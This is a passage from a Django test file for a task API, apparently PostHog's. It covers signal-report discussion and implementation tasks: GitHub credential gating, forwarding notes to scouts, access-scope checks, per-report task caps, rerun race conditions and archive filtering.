            ("pilot_broken_github", tasks_access.DesktopAccessDecision.ALLOWED, False, True),
        ]
    )
    def test_discussion_starts_repo_less_and_credential_follows_the_desktop_gate(
        self, _name, decision, entitled, pilot=False
    ):
        # A "Discuss" kickoff never clones: the sandbox boots repo-less so the first answer is not
        # held behind a checkout. It is also credential-less for a caller the gate refuses, so the
        # generally-available Inbox never 403s on the click this path exists to unblock. An
        # unverifiable gate degrades to that same shape rather than failing the click. An entitled
        # caller carries the team credential instead, which is what lets the agent clone a private
        # repository on demand and update the report's pull request.
        from products.signals.backend.models import SignalReport, SignalReportArtefact

        Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="gh-cascade",
            config={"installation_id": "gh-cascade"},
            sensitive_config={},
            errors="TOKEN_REFRESH_FAILED" if pilot else "",
            repository_cache=[{"full_name": "acme/web", "name": "web", "id": 1}],
            repository_cache_updated_at=django_timezone.now(),
        )
        report = SignalReport.objects.create(team=self.team)
        SignalReportArtefact.objects.create(
            team=self.team,
            report=report,
            type=SignalReportArtefact.ArtefactType.REPO_SELECTION,
            content=RepoSelectionResult(repository=None, reason="test").model_dump_json(),
        )

        gate = {"side_effect": decision} if isinstance(decision, Exception) else {"return_value": decision}
        with (
            patch("products.tasks.backend.logic.services.code_usage_gate.get_desktop_access_decision", **gate),
            patch("products.signals.backend.facade.github_optional.github_optional_pilot_enabled", return_value=pilot),
        ):
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": "Discuss report",
                    "description": "Let's discuss this report",
                    "origin_product": "signal_report",
                    "signal_report": str(report.id),
                    "signal_report_task_relationship": "discussion",
                },
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertIsNone(data["repository"])
        task = Task.objects.get(id=data["id"])
        self.assertEqual(task.github_integration is not None, entitled)
        self.assertEqual(tasks_facade.task_exempt_from_code_access(data["id"], self.team.id), not entitled)

    def test_entitled_discussion_with_no_resolvable_repository_still_carries_the_credential(self):
        # Ambiguous repositories resolve to nothing, and a discussion that stopped there used to
        # start credential-less, so the agent could not clone the private repository it names mid
        # conversation. The credential follows the entitlement, not the repository.
        from products.signals.backend.models import SignalReport

        Integration.objects.create(
            team=self.team,
            kind="github",
            integration_id="gh-ambiguous",
            config={"installation_id": "gh-ambiguous"},
            sensitive_config={},
            repository_cache=[
                {"full_name": "acme/web", "name": "web", "id": 1},
                {"full_name": "acme/api", "name": "api", "id": 2},
            ],
            repository_cache_updated_at=django_timezone.now(),
        )
        report = SignalReport.objects.create(team=self.team)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Discuss report",
                "description": "Let's discuss this report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "discussion",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertIsNone(data["repository"])
        task = Task.objects.get(id=data["id"])
        self.assertIsNotNone(task.github_integration)
        self.assertFalse(tasks_facade.task_exempt_from_code_access(data["id"], self.team.id))

    def test_create_task_with_signal_report_discussion_records_artefact_without_gate_row(self):
        from products.signals.backend.models import SignalReport, SignalReportTask
        from products.signals.backend.task_run_artefacts import (
            TASK_RUN_TYPE_DISCUSSION,
            TASK_RUN_TYPE_IMPLEMENTATION,
            signals_task_ids,
        )

        report = SignalReport.objects.create(team=self.team)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Discuss report",
                "description": "Let's discuss this report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "discussion",
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        # A discussion link is recorded as a discussion task_run artefact only — it must NOT open the
        # implementation spend gate (no SignalReportTask row, no implementation artefact), otherwise a
        # discuss-the-report task would block the auto-start pipeline.
        self.assertEqual(signals_task_ids(report_id=str(report.id), type=TASK_RUN_TYPE_DISCUSSION), [data["id"]])
        self.assertEqual(signals_task_ids(report_id=str(report.id), type=TASK_RUN_TYPE_IMPLEMENTATION), [])
        self.assertFalse(SignalReportTask.objects.filter(report=report, task_id=data["id"]).exists())

    @parameterized.expand([("discussion", True), ("implementation", False), ("triage", False)])
    def test_signal_report_task_forwards_discussion_question_as_scout_note(self, relationship, should_forward):
        # Wiring guard: a "Discuss" kickoff (and only a discussion relationship) forwards the user's
        # question to the report's scout as a REPORT_DISCUSSION note. Guards the facade hook firing for
        # discussion but not for implementation or free-form labels (which would spam a note on every
        # PR kickoff), and the URL-prefix strip end to end.
        from products.signals.backend.models import SignalReport, SignalScoutNote

        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")
        with patch(
            "products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository", return_value="acme/web"
        ):
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": "Discuss report",
                    "description": _DISCUSS_PROMPT,
                    "origin_product": "signal_report",
                    "signal_report": str(report.id),
                    "signal_report_task_relationship": relationship,
                },
                format="json",
            )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        notes = SignalScoutNote.objects.for_team(self.team.id).filter(origin=SignalScoutNote.Origin.REPORT_DISCUSSION)
        if should_forward:
            note = notes.get()
            self.assertIn("Is this still happening?", note.content)
            self.assertNotIn("https://us.posthog.com", note.content)
            self.assertEqual(note.skill_name, "")  # no authoring run recorded → addressed to the whole fleet
        else:
            self.assertFalse(notes.exists())

    def _post_discussion_task(self, report_id, description=_DISCUSS_PROMPT, discussion_question=None):
        data = {
            "title": "Discuss report",
            "description": description,
            "origin_product": "signal_report",
            "signal_report": str(report_id),
            "signal_report_task_relationship": "discussion",
        }
        if discussion_question is not None:
            data["signal_report_discussion_question"] = discussion_question
        return self.client.post(
            "/api/projects/@current/tasks/",
            data,
            format="json",
        )

    def _discussion_notes(self):
        from products.signals.backend.models import SignalScoutNote

        return SignalScoutNote.objects.for_team(self.team.id).filter(origin=SignalScoutNote.Origin.REPORT_DISCUSSION)

    def test_discussion_note_targets_authoring_scout(self):
        # A discussion note is addressed to the scout that authored the report (resolved from its run
        # rows), so a reviewer's question reaches the right scout rather than the whole fleet.
        from posthog.models.scoping import team_scope

        from products.signals.backend.models import SignalReport, SignalScoutConfig, SignalScoutRun
        from products.skills.backend.models.skills import LLMSkill

        skill_name = "signals-scout-error-tracking"
        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")
        LLMSkill.objects.create(team=self.team, name=skill_name, description="scout", body="# scout")
        scout_task = Task.objects.create(
            team=self.team, title="scout run", description="scout run", origin_product=Task.OriginProduct.SIGNALS_SCOUT
        )
        with team_scope(self.team.id):
            config, _ = SignalScoutConfig.objects.get_or_create(team=self.team, skill_name=skill_name)
            SignalScoutRun.objects.create(
                team=self.team,
                task_run=TaskRun.objects.create(task=scout_task, team=self.team),
                scout_config=config,
                skill_name=skill_name,
                skill_version=1,
                emitted_report_ids=[str(report.id)],
            )

        self.assertEqual(self._post_discussion_task(report.id).status_code, status.HTTP_201_CREATED)
        note = self._discussion_notes().get()
        self.assertEqual(note.skill_name, skill_name)
        # The scout learns whose preferences and routing the question reflects.
        actor_clause, _, _ = note.content.partition(" opened a discussion on report")
        self.assertIn(self.user.email, actor_clause)

    @parameterized.expand(
        [
            ("task_write_only", ["task:read", "task:write"], False),
            ("with_note_scopes", ["task:read", "task:write", "signal_scout:write", "llm_skill:write"], True),
            ("all_access", ["*"], True),
        ]
    )
    def test_discussion_note_requires_the_note_write_scopes(self, _name, scopes, should_forward):
        # Creating a discussion task needs only task:write, but the note the question becomes is the
        # only path that question takes to a scout — so a token without the scopes the notes API
        # demands still gets its task, and no steering note. Full stack, so the viewset reading the
        # credential's scopes is covered along with the gate itself.
        from posthog.models.personal_api_key import PersonalAPIKey
        from posthog.models.utils import generate_random_token_personal, hash_key_value

        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")
        key_value = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            label="Test key", user=self.user, secure_value=hash_key_value(key_value), scopes=scopes
        )
        self.client.logout()

        response = self.client.post(
            f"/api/projects/{self.team.id}/tasks/",
            {
                "title": "Discuss report",
                "description": _DISCUSS_PROMPT,
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "discussion",
            },
            format="json",
            HTTP_AUTHORIZATION=f"Bearer {key_value}",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertEqual(self._discussion_notes().exists(), should_forward)

    def test_discussion_note_skipped_when_user_lacks_skill_editor_access(self):
        # A caller who couldn't write a scout note by hand (no llm_skill editor access) can't plant one
        # via a discussion, even though creating the task needs only task:write.
        from products.access_control.backend.facade.user_access_control import UserAccessControl
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")

        def deny_llm_skill(self, resource, *args, **kwargs):
            return resource != "llm_skill"

        with patch.object(
            UserAccessControl, "check_access_level_for_resource", autospec=True, side_effect=deny_llm_skill
        ):
            response = self._post_discussion_task(report.id)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(self._discussion_notes().exists())

    def test_discussion_note_forwarding_is_best_effort(self):
        # Forwarding is a post-commit side effect: if the note write fails, the discussion task is still
        # created (never a 5xx) and simply no note lands.
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")
        with patch("products.signals.backend.discussion_notes.leave_note", side_effect=RuntimeError("boom")):
            response = self._post_discussion_task(report.id)

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(self._discussion_notes().exists())

    def test_discussion_note_skipped_for_blank_question(self):
        # A discuss kickoff whose question is empty (only the URL prefix) forwards nothing.
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team, title="Checkout errors spiked")
        response = self._post_discussion_task(
            report.id, description="Let's discuss this PostHog Inbox report: x\n\n   "
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(self._discussion_notes().exists())

    @parameterized.expand([("question", "Why now?", True), ("blank", "", False)])
    def test_explicit_discussion_question_controls_forwarding(self, _name, question, should_forward):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team, title="New report title")
        response = self._post_discussion_task(
            report.id,
            description="Discuss report: Old report title — stale question",
            discussion_question=question,
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        if should_forward:
            note = self._discussion_notes().get()
            self.assertIn("Why now?", note.content)
            self.assertNotIn("stale question", note.content)
        else:
            self.assertFalse(self._discussion_notes().exists())

    def test_create_task_with_signal_report_accepts_free_form_relationship(self):
        from products.signals.backend.models import SignalReport, SignalReportTask
        from products.signals.backend.task_run_artefacts import signals_task_ids

        # The relationship is a free-form task_run label (bar the reserved pipeline labels). A
        # non-implementation relationship records only the work-log artefact (no SignalReportTask
        # gate row).
        report = SignalReport.objects.create(team=self.team)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Triage",
                "description": "From a signal report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "triage",
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(signals_task_ids(report_id=str(report.id), type="triage"), [data["id"]])
        self.assertFalse(SignalReportTask.objects.filter(report=report, task_id=data["id"]).exists())

    def _post_signal_report_task(self, report_id, relationship, title="Report task"):
        with patch(
            "products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository", return_value="acme/web"
        ):
            return self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": title,
                    "description": "From a signal report",
                    "origin_product": "signal_report",
                    "signal_report": str(report_id),
                    "signal_report_task_relationship": relationship,
                },
                format="json",
            )

    def _create_implementation_task_with_runs(self, report, run_specs, deleted=False):
        from products.signals.backend.models import SignalReportTask

        task = Task.objects.create(
            team=self.team,
            title="Prior implementation",
            description="Prior",
            origin_product=Task.OriginProduct.SIGNAL_REPORT,
            signal_report=report,
            deleted=deleted,
        )
        SignalReportTask.objects.create(team=self.team, report=report, task=task, relationship="implementation")
        for run_status, pr_url in run_specs:
            TaskRun.objects.create(
                task=task, team=self.team, status=run_status, output={"pr_url": pr_url} if pr_url else None
            )
        return task

    @parameterized.expand([("research",), ("repo_selection",), ("scout",)])
    def test_reserved_signal_report_task_relationships_rejected(self, relationship):
        # These labels mark server-side pipeline work; a client asserting one would misrepresent a
        # user-started task and dodge the per-report discussion cap (which exempts pipeline labels).
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        response = self._post_signal_report_task(report.id, relationship)
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "signal_report_task_relationship")

    def test_reserved_relationships_match_signals_pipeline_vocabulary(self):
        # The serializer's reserved set is a string-literal copy (presentation must not import
        # signals internals). If signals grows a pipeline label the serializer doesn't reserve,
        # clients can assert it and the label is also exempt from the per-report discussion
        # count — uncapped report-started runs.
        from products.signals.backend.artefact_schemas import TASK_RUN_TYPE_IMPLEMENTATION
        from products.signals.backend.task_run_artefacts import _PIPELINE_TASK_RUN_TYPES
        from products.tasks.backend.presentation.serializers import _SERVER_ONLY_SIGNAL_REPORT_TASK_RELATIONSHIPS

        # `implementation` is the one pipeline label clients may assert (it opens the auto-start
        # spend gate and is capped by the one-live-implementation rule instead).
        self.assertEqual(
            _SERVER_ONLY_SIGNAL_REPORT_TASK_RELATIONSHIPS, _PIPELINE_TASK_RUN_TYPES - {TASK_RUN_TYPE_IMPLEMENTATION}
        )

    @parameterized.expand(
        [
            # a live implementation claims the report's one slot, and the message says it is live
            ("created_never_run", [], False, status.HTTP_429_TOO_MANY_REQUESTS, "already in progress"),
            # a first run that never started stops holding the slot once its grace period ends
            ("created_never_run_past_grace", [], False, status.HTTP_201_CREATED, None, timedelta(minutes=3)),
            (
                "run_in_progress",
                [("in_progress", None)],
                False,
                status.HTTP_429_TOO_MANY_REQUESTS,
                "already in progress",
            ),
            # a shipped PR claims the slot for good, whatever status the run that shipped it ended on
            (
                "failed_but_pr_shipped",
                [("failed", "https://github.com/acme/web/pull/1")],
                False,
                status.HTTP_429_TOO_MANY_REQUESTS,
                "already has a pull request",
            ),
            (
                "completed_and_pr_shipped",
                [("completed", "https://github.com/acme/web/pull/1")],
                False,
                status.HTTP_429_TOO_MANY_REQUESTS,
                "already has a pull request",
            ),
            # a prior implementation that ended with nothing to show (or a deleted task) releases it.
            # `completed` counts: the agent stops without a PR when the fix would be wrong, and that
            # used to lock the report out of ever being tried again.
            ("all_runs_failed", [("failed", None), ("failed", None)], False, status.HTTP_201_CREATED, None),
            ("run_cancelled_no_pr", [("cancelled", None)], False, status.HTTP_201_CREATED, None),
            ("run_completed_no_pr", [("completed", None)], False, status.HTTP_201_CREATED, None),
            ("prior_task_deleted", [("in_progress", None)], True, status.HTTP_201_CREATED, None),
        ]
    )
    def test_second_implementation_task_per_report_gated_on_prior_state(
        self, _name, run_specs, prior_deleted, expected_status, expected_detail, prior_age=timedelta(0)
    ):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        prior = self._create_implementation_task_with_runs(report, run_specs, deleted=prior_deleted)
        Task.objects.filter(id=prior.id).update(created_at=django_timezone.now() - prior_age)

        response = self._post_signal_report_task(report.id, "implementation")

        self.assertEqual(response.status_code, expected_status)
        if expected_status == status.HTTP_429_TOO_MANY_REQUESTS:
            self.assertEqual(response.json()["code"], "signal_report_task_cap")
            self.assertIn(expected_detail, response.json()["error"])
            self.assertFalse(Task.objects.filter(title="Report task").exists())

    # A person and their agents count as one owner: their own agent's claim lets them start a task, a teammate's
    # agent claim does not.
    @parameterized.expand(
        [("own_agent", True, status.HTTP_201_CREATED), ("teammate_agent", False, status.HTTP_429_TOO_MANY_REQUESTS)]
    )
    def test_implementation_creation_respects_an_external_claim(self, _name, own_agent, expected_status):
        from products.signals.backend.models import SignalReport, SignalReportAssignment

        holder = self.user if own_agent else self.create_organization_user("teammate")
        report = SignalReport.objects.create(team=self.team)
        assignment = SignalReportAssignment.all_teams.create(
            team=self.team, report=report, actor_kind="agent", actor_user=holder, actor_agent="test-agent"
        )
        response = self._post_signal_report_task(report.id, "implementation")
        self.assertEqual(response.status_code, expected_status)
        assignment.refresh_from_db()
        self.assertEqual(assignment.actor_agent, "test-agent")
        self.assertEqual(Task.objects.filter(title="Report task").exists(), own_agent)

    @parameterized.expand(
        [
            # Another task took the slot this one released, so rerunning would make two live
            # implementations for the report.
            ("another_task_holds_the_slot", True, True),
            # Nothing else claimed it, so the ordinary "my run failed, try again" path stands.
            ("reclaims_its_own_released_slot", False, False),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_rerunning_a_released_implementation_rechecks_the_report_slot(
        self, _name, create_second_task, expect_refused, mock_workflow
    ):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        # Every run failed without a PR, which releases the slot for a second implementation.
        task = self._create_implementation_task_with_runs(report, [("failed", None), ("failed", None)])
        if create_second_task:
            self.assertEqual(
                self._post_signal_report_task(report.id, "implementation").status_code, status.HTTP_201_CREATED
            )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        if expect_refused:
            self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
            self.assertEqual(response.json()["code"], "signal_report_task_cap")
            mock_workflow.assert_not_called()
        else:
            self.assertNotEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_rerun_refuses_when_the_slot_is_taken_after_the_preflight_check(self, mock_workflow):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        task = self._create_implementation_task_with_runs(report, [("failed", None)])
        original_create_run = Task.create_run

        def claim_the_slot_then_create_the_run(task_being_run, *args, **kwargs):
            # Stands in for a create that lands in the window between the pre-flight check and
            # the run insert that claims the slot. Only a check holding the report lock across
            # the insert catches it, so removing that check turns this back into two live
            # implementations for one report.
            self._post_signal_report_task(report.id, "implementation")
            return original_create_run(task_being_run, *args, **kwargs)

        with patch.object(Task, "create_run", autospec=True, side_effect=claim_the_slot_then_create_the_run):
            response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "signal_report_task_cap")
        mock_workflow.assert_not_called()
        self.assertFalse(TaskRun.objects.filter(task=task, status=TaskRun.Status.QUEUED).exists())

    @parameterized.expand(
        [
            ("implementation", "implementation", True, False, ["acme/web", "acme/assets"], "default"),
            ("implementation_without_image_default", "implementation", False, False, ["acme/web", "acme/assets"], None),
            (
                "implementation_with_requested_image",
                "implementation",
                True,
                True,
                ["acme/web", "acme/assets"],
                "requested",
            ),
            ("discussion", "discussion", True, False, None, None),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_inbox_started_implementation_run_gets_the_project_defaults(
        self, _name, relationship, image_default, request_image, expected_access, expected_image, _mock_workflow
    ):
        from products.signals.backend.models import SignalReport, SignalTeamConfig

        default_image_id = uuid.uuid4()
        SignalTeamConfig.objects.create(
            team=self.team,
            implementation_repositories=["acme/assets", "other-owner/assets"],
            implementation_custom_image_id=default_image_id if image_default else None,
        )
        with team_scope(self.team.id):
            requested_image = SandboxCustomImage.objects.create(
                team=self.team,
                name="Requested image",
                status=SandboxCustomImage.Status.READY,
                modal_image_name="posthog-test-image:latest",
            )
        report = SignalReport.objects.create(team=self.team)
        create_response = self._post_signal_report_task(report.id, relationship)
        self.assertEqual(create_response.status_code, status.HTTP_201_CREATED)
        task = Task.objects.get(id=create_response.json()["id"])

        run_response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"custom_image_id": str(requested_image.id)} if request_image else {},
            format="json",
        )

        self.assertEqual(run_response.status_code, status.HTTP_200_OK, run_response.json())
        run = TaskRun.objects.get(task=task)
        self.assertEqual(run.state.get("github_access_repositories"), expected_access)
        self.assertEqual("`acme/assets`" in task.description, expected_access is not None)
        self.assertEqual(
            run.state.get("custom_image_id"),
            {"default": str(default_image_id), "requested": str(requested_image.id), None: None}[expected_image],
        )

    @parameterized.expand(
        [
            ("discussion_with_code_access", "discussion", True, True, True),
            ("discussion_without_code_access", "discussion", False, True, False),
            ("discussion_without_github", "discussion", True, False, False),
            ("research", "research", True, True, False),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_report_discussion_run_gets_the_image_default_with_code_access(
        self, _name, relationship, code_access, github_connected, expects_image, _mock_workflow
    ):
        from products.signals.backend.models import SignalReport, SignalTeamConfig

        self._desktop_access_enabled = code_access
        integration = (
            Integration.objects.create(team=self.team, kind="github", integration_id="gh-defaults", config={})
            if github_connected
            else None
        )
        default_image_id = uuid.uuid4()
        SignalTeamConfig.objects.create(team=self.team, implementation_custom_image_id=default_image_id)
        report = SignalReport.objects.create(team=self.team)
        if relationship == "research":
            task = Task.objects.create(
                team=self.team,
                title="Research report",
                description="Research",
                origin_product=Task.OriginProduct.SIGNAL_REPORT,
                profile="signals.research",
                signal_report=report,
                github_integration=integration,
                created_by=self.user,
            )
        else:
            create_response = self._post_signal_report_task(report.id, relationship)
            self.assertEqual(create_response.status_code, status.HTTP_201_CREATED)
            task = Task.objects.get(id=create_response.json()["id"])

        run_response = self.client.post(f"/api/projects/@current/tasks/{task.id}/run/")

        self.assertEqual(run_response.status_code, status.HTTP_200_OK, run_response.json())
        run = TaskRun.objects.get(task=task)
        self.assertEqual(run.state.get("custom_image_id"), str(default_image_id) if expects_image else None)

    def test_discussion_task_cap_per_report_counts_free_form_labels(self):
        from products.signals.backend.models import SignalReport
        from products.signals.backend.task_run_artefacts import MAX_DISCUSSION_TASKS_PER_REPORT

        report = SignalReport.objects.create(team=self.team)
        # Free-form labels share the discussion bucket — otherwise a made-up label resets the cap.
        labels = [("discussion", "brainstorm")[index % 2] for index in range(MAX_DISCUSSION_TASKS_PER_REPORT)]
        for label in labels:
            self.assertEqual(self._post_signal_report_task(report.id, label).status_code, status.HTTP_201_CREATED)

        response = self._post_signal_report_task(report.id, "discussion")

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "signal_report_task_cap")
        # An exhausted discussion cap must not consume the implementation slot, and vice versa.
        self.assertEqual(
            self._post_signal_report_task(report.id, "implementation").status_code, status.HTTP_201_CREATED
        )

    def test_report_task_cap_counts_tasks_across_team_members(self):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        self.assertEqual(
            self._post_signal_report_task(report.id, "implementation").status_code, status.HTTP_201_CREATED
        )

        other_user = self.create_organization_user()
        self.client.force_login(other_user)
        response = self._post_signal_report_task(report.id, "implementation")

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "signal_report_task_cap")

    def test_create_task_ignores_client_internal_flag(self):
        # A client-set internal=True on a signals-origin task would drop the interactive-run budget
        # marker at the gateway; the field is server-only, so the key is silently ignored.
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Report task",
                "description": "From a signal report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "discussion",
                "internal": True,
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(Task.objects.get(id=response.json()["id"]).internal)

    def test_update_task_ignores_client_internal_flag(self):
        task = self.create_task("Mine")
        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"internal": True},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertFalse(task.internal)

    def test_signal_report_create_throttle_skips_other_origins(self):
        from products.signals.backend.facade.testing import report_task_run_limits_payload
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        other_report = SignalReport.objects.create(team=self.team)
        with report_task_run_limits_payload({"default": {"per_day": 1}}):
            self.assertEqual(
                self._post_signal_report_task(report.id, "discussion").status_code, status.HTTP_201_CREATED
            )
            self.assertEqual(
                self._post_signal_report_task(other_report.id, "discussion").status_code,
                status.HTTP_429_TOO_MANY_REQUESTS,
            )
            # The throttle is scoped to signal-report creates; the shared endpoint stays open.
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {"title": "Plain task", "description": "Unrelated", "origin_product": "user_created"},
                format="json",
            )
            self.assertEqual(response.status_code, status.HTTP_201_CREATED)

    def test_create_task_with_signal_report_different_team_rejected(self):
        from products.signals.backend.models import SignalReport

        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        report = SignalReport.objects.create(team=other_team)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Cross-team Task",
                "description": "Should be rejected",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_patch_cannot_change_origin_product(self):
        task = self.create_task("Mine")
        self.assertEqual(task.origin_product, Task.OriginProduct.USER_CREATED)
        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"origin_product": "signal_report"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertEqual(task.origin_product, Task.OriginProduct.USER_CREATED)

    def test_patch_cannot_change_signal_report(self):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        task = self.create_task("Mine")
        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"signal_report": str(report.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertIsNone(task.signal_report_id)

    @parameterized.expand(
        [
            ("refused_origin_without_repository", Task.OriginProduct.WORKFLOW, "github_integration", [], None, False),
            (
                "refused_origin_removing_its_repository",
                Task.OriginProduct.WORKFLOW,
                "github_integration",
                ["posthog/posthog"],
                [],
                False,
            ),
            (
                "refused_origin_adding_a_repository",
                Task.OriginProduct.WORKFLOW,
                "github_integration",
                [],
                ["posthog/posthog"],
                True,
            ),
            (
                "opted_in_origin_without_repository",
                Task.OriginProduct.USER_CREATED,
                "github_integration",
                [],
                None,
                True,
            ),
            (
                "refused_origin_personal_integration_only",
                Task.OriginProduct.WORKFLOW,
                "github_user_integration",
                [],
                None,
                False,
            ),
            (
                "opted_in_origin_personal_integration_only",
                Task.OriginProduct.USER_CREATED,
                "github_user_integration",
                [],
                None,
                True,
            ),
        ]
    )
    @patch("products.tasks.backend.facade.api.inaccessible_repositories_via_integration", return_value=[])
    def test_patch_attaches_github_only_where_create_would(
        self,
        _name: str,
        origin_product: Task.OriginProduct,
        patched_field: str,
        repositories: list[str],
        patched_repositories: list[str] | None,
        attaches_github: bool,
        _mock_repository_access: MagicMock,
    ):
        integration = Integration.objects.create(team=self.team, kind="github", config={})
        task = Task.objects.create(
            team=self.team,
            created_by=self.user,
            title="Task",
            description="Task",
            origin_product=origin_product,
            repository=repositories[0] if repositories else None,
            repositories=repositories,
            github_integration=integration if repositories else None,
        )
        patched_id = (
            _grant_user_github_access(self.user).id if patched_field == "github_user_integration" else integration.id
        )
        body: dict = {patched_field: str(patched_id)}
        if patched_repositories is not None:
            body["repositories"] = patched_repositories

        response = self.client.patch(f"/api/projects/@current/tasks/{task.id}/", body, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK, response.json())
        task.refresh_from_db()
        self.assertEqual(getattr(task, f"{patched_field}_id"), patched_id if attaches_github else None)

    def test_update_task(self):
        task = self.create_task("Original Task")

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/",
            {"title": "Updated Task"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["title"], "Updated Task")

    def test_delete_task(self):
        task = self.create_task("Task to Delete")

        response = self.client.delete(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_204_NO_CONTENT)

        task.refresh_from_db()
        self.assertTrue(task.deleted)
        self.assertIsNotNone(task.deleted_at)

    @parameterized.expand(
        [
            # (archived_param, expected_titles)
            ("default_excludes_archived", None, {"Active"}),
            ("archived_true_returns_only_archived", "true", {"Archived"}),
            ("archived_all_returns_both", "all", {"Active", "Archived"}),
            ("archived_false_returns_only_active", "false", {"Active"}),
        ]
    )
    def test_list_tasks_archived_filter(self, _name, archived_param, expected_titles):
        active_task = self.create_task("Active")
        archived_task = self.create_task("Archived")
        archived_task.archived = True
        archived_task.archived_at = django_timezone.now()
        archived_task.save(update_fields=["archived", "archived_at"])

        url = "/api/projects/@current/tasks/"
        if archived_param is not None:
            url = f"{url}?archived={archived_param}"
        response = self.client.get(url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        results = response.json()["results"]
        titles = {task["title"] for task in results}
        self.assertEqual(titles, expected_titles)
        # The expected set drives which task UUIDs we expect to come back.
        expected_ids: set[str] = set()
        if "Active" in expected_titles:
            expected_ids.add(str(active_task.id))
        if "Archived" in expected_titles:
            expected_ids.add(str(archived_task.id))
        self.assertEqual({task["id"] for task in results}, expected_ids)

    def test_list_tasks_rejects_invalid_archived_value(self):
        self.create_task("Active")

        response = self.client.get("/api/projects/@current/tasks/?archived=foo")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand(
        [
            ("default", "", ["Filed later", "Still running"]),
